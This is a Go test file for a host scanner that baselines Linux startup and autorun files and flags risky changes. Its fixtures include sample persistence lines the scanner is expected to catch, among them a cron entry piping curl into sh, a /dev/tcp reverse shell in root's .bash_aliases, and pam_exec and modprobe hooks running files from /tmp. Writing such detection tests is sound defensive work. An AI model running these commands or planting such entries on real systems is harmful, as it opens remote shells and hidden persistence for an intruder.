package scan

import (
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/collect"
)

func autorun(path, hash string, lines ...string) collect.WatchedFile {
	return collect.WatchedFile{Path: path, SHA256: strings.Repeat(hash, 64), Size: 1, Owner: "root", Mode: "644", Lines: lines}
}

func stockAutorun() []collect.WatchedFile {
	return []collect.WatchedFile{
		autorun("/etc/pam.d/common-session", "a", "session required pam_unix.so"),
		autorun("/etc/ssh/sshd_config", "a", "UsePAM yes"),
		autorun("/etc/cron.daily/dpkg", "a", "/usr/libexec/dpkg/dpkg-db-backup"),
	}
}

func autorunFound(r *Result) []string {
	var out []string
	for _, f := range r.Findings {
		out = append(out, f.CheckID+" "+string(f.Severity)+" "+f.Evidence["path"])
	}
	slices.Sort(out)
	return out
}

func TestAutorunDrift(t *testing.T) {
	st := openStore(t)
	f := cleanFacts()
	// What the facts without these files leave to review.
	pending := scanWith(t, openStore(t), Meta{}, f).Baseline.Pending
	f.Files = append(f.Files, stockAutorun()...)
	if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 || r.Baseline.Pending != pending {
		t.Fatalf("first scan: %v %+v", autorunFound(r), r.Baseline)
	}
	f.Files[len(f.Files)-2] = autorun("/etc/ssh/sshd_config", "b", "UsePAM yes", "PermitRootLogin yes")
	f.Files = append(f.Files, autorun("/etc/udev/rules.d/a.rules", "a", `RUN+="/bin/true"`))
	want := []string{"S7 high /etc/ssh/sshd_config", "S7 medium /etc/udev/rules.d/a.rules"}
	if r := scanWith(t, st, Meta{}, f); !slices.Equal(autorunFound(r), want) {
		t.Errorf("findings = %v, want %v", autorunFound(r), want)
	}
}

// A host scanned before these files were collected gets no flood, only what
// is plainly risky.
func TestUpgradeToAutorunFiles(t *testing.T) {
	st := openStore(t)
	savedByAnEarlierVersion(t, st, cleanFacts())
	f := cleanFacts()
	f.Host.Root = true
	f.Files = append(f.Files, stockAutorun()...)
	f.Files = append(f.Files,
		autorun("/etc/ssh/sshd_config.d/a.conf", "a", "PermitRootLogin yes"),
		autorun("/var/spool/cron/atjobs/a1", "a", "/usr/bin/true"),
		autorun("/etc/pam.d/x", "a", "session optional pam_exec.so /tmp/x"),
		autorun("/etc/cron.hourly/x", "a", "curl http://example.invalid | sh"))
	want := []string{"S1 high /etc/cron.hourly/x", "S7 high /etc/pam.d/x"}
	r := scanWith(t, st, Meta{}, f)
	if !slices.Equal(autorunFound(r), want) {
		t.Fatalf("findings = %v, want %v", autorunFound(r), want)
	}
	for _, x := range r.Findings {
		if x.BaselineStatus != "suspicious" || !strings.HasPrefix(x.Title, "Found on the first look here") {
			t.Errorf("%+v", x)
		}
	}
	// After the first look, a new file is new.
	f.Files = append(f.Files, autorun("/etc/update-motd.d/99", "a", "true"))
	if r := scanWith(t, st, Meta{}, f); !slices.Contains(autorunFound(r), "S7 medium /etc/update-motd.d/99") {
		t.Errorf("findings = %v", autorunFound(r))
	}
}

// A scan that could not read these files neither forgets them nor, later,
// reports them as new. The startup files are another collector's.
func TestAutorunCollectorFailed(t *testing.T) {
	st := openStore(t)
	f := cleanFacts()
	f.Files = append(f.Files, stockAutorun()...)
	scanWith(t, st, Meta{}, f)
	r := scanWith(t, st, Meta{}, cleanFacts(), errors.New("autorun: failed"))
	if len(r.Removed) != 0 {
		t.Errorf("removed %+v", r.Removed)
	}
	if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 {
		t.Errorf("findings = %v", autorunFound(r))
	}
	// The first scan fails for them: the next one is their first look.
	st = openStore(t)
	scanWith(t, st, Meta{}, cleanFacts(), errors.New("autorun: failed"))
	if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 {
		t.Errorf("after a failed first look: %v", autorunFound(r))
	}
}

// The startup places added later: ordinary files on a known host raise
// nothing, risky ones do, and a later file is new.
func TestUpgradeToMoreStartupPlaces(t *testing.T) {
	st := openStore(t)
	before := cleanFacts()
	before.Host.Root = true
	before.Files = append(before.Files, stockAutorun()...)
	before.Files = append(before.Files, autorun("/etc/skel/.bashrc", "a", "x=1"), autorun("/home/a/.bashrc", "b", "x=2"))
	savedByAnEarlierVersion(t, st, before)

	f := before
	f.Files = append(slices.Clone(before.Files),
		autorun("/etc/skel/.bash_logout", "c", "clear"), autorun("/root/.bash_logout", "c", "clear"), autorun("/home/a/.bash_logout", "d", "clear -x"),
		autorun("/home/a/.bash_aliases", "a", "alias sudo='sudo '", "alias t='cd /tmp/work'"),
		autorun("/home/a/.ssh/rc", "a", "xauth -q -"), autorun("/etc/modules-load.d/k8s.conf", "a", "overlay"),
		autorun("/etc/modprobe.d/cis.conf", "a", "install cramfs /bin/true"))
	for i := 0; i < 2; i++ {
		if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 {
			t.Fatalf("scan %d: %v", i, autorunFound(r))
		}
	}
	f.Files = append(f.Files, autorun("/home/b/.bash_logout", "e", "clear"), autorun("/etc/modules-load.d/x.conf", "a", "x"), autorun("/etc/ssh/sshrc", "a", "/tmp/x"))
	want := []string{"S4 medium /home/b/.bash_logout", "S7 high /etc/ssh/sshrc", "S7 medium /etc/modules-load.d/x.conf"}
	if r := scanWith(t, st, Meta{}, f); !slices.Equal(autorunFound(r), want) {
		t.Errorf("findings = %v, want %v", autorunFound(r), want)
	}

	// On the first look, only what is plainly risky.
	st = openStore(t)
	savedByAnEarlierVersion(t, st, before)
	f.Files = append(f.Files, autorun("/root/.bash_aliases", "a", "bash -i >& /dev/tcp/203.0.113.1/4444"), autorun("/etc/modprobe.d/y.conf", "a", "install y /tmp/y"))
	want = []string{"S4 high /root/.bash_aliases", "S7 high /etc/modprobe.d/y.conf", "S7 high /etc/ssh/sshrc"}
	if r := scanWith(t, st, Meta{}, f); !slices.Equal(autorunFound(r), want) {
		t.Errorf("first look = %v, want %v", autorunFound(r), want)
	}
}
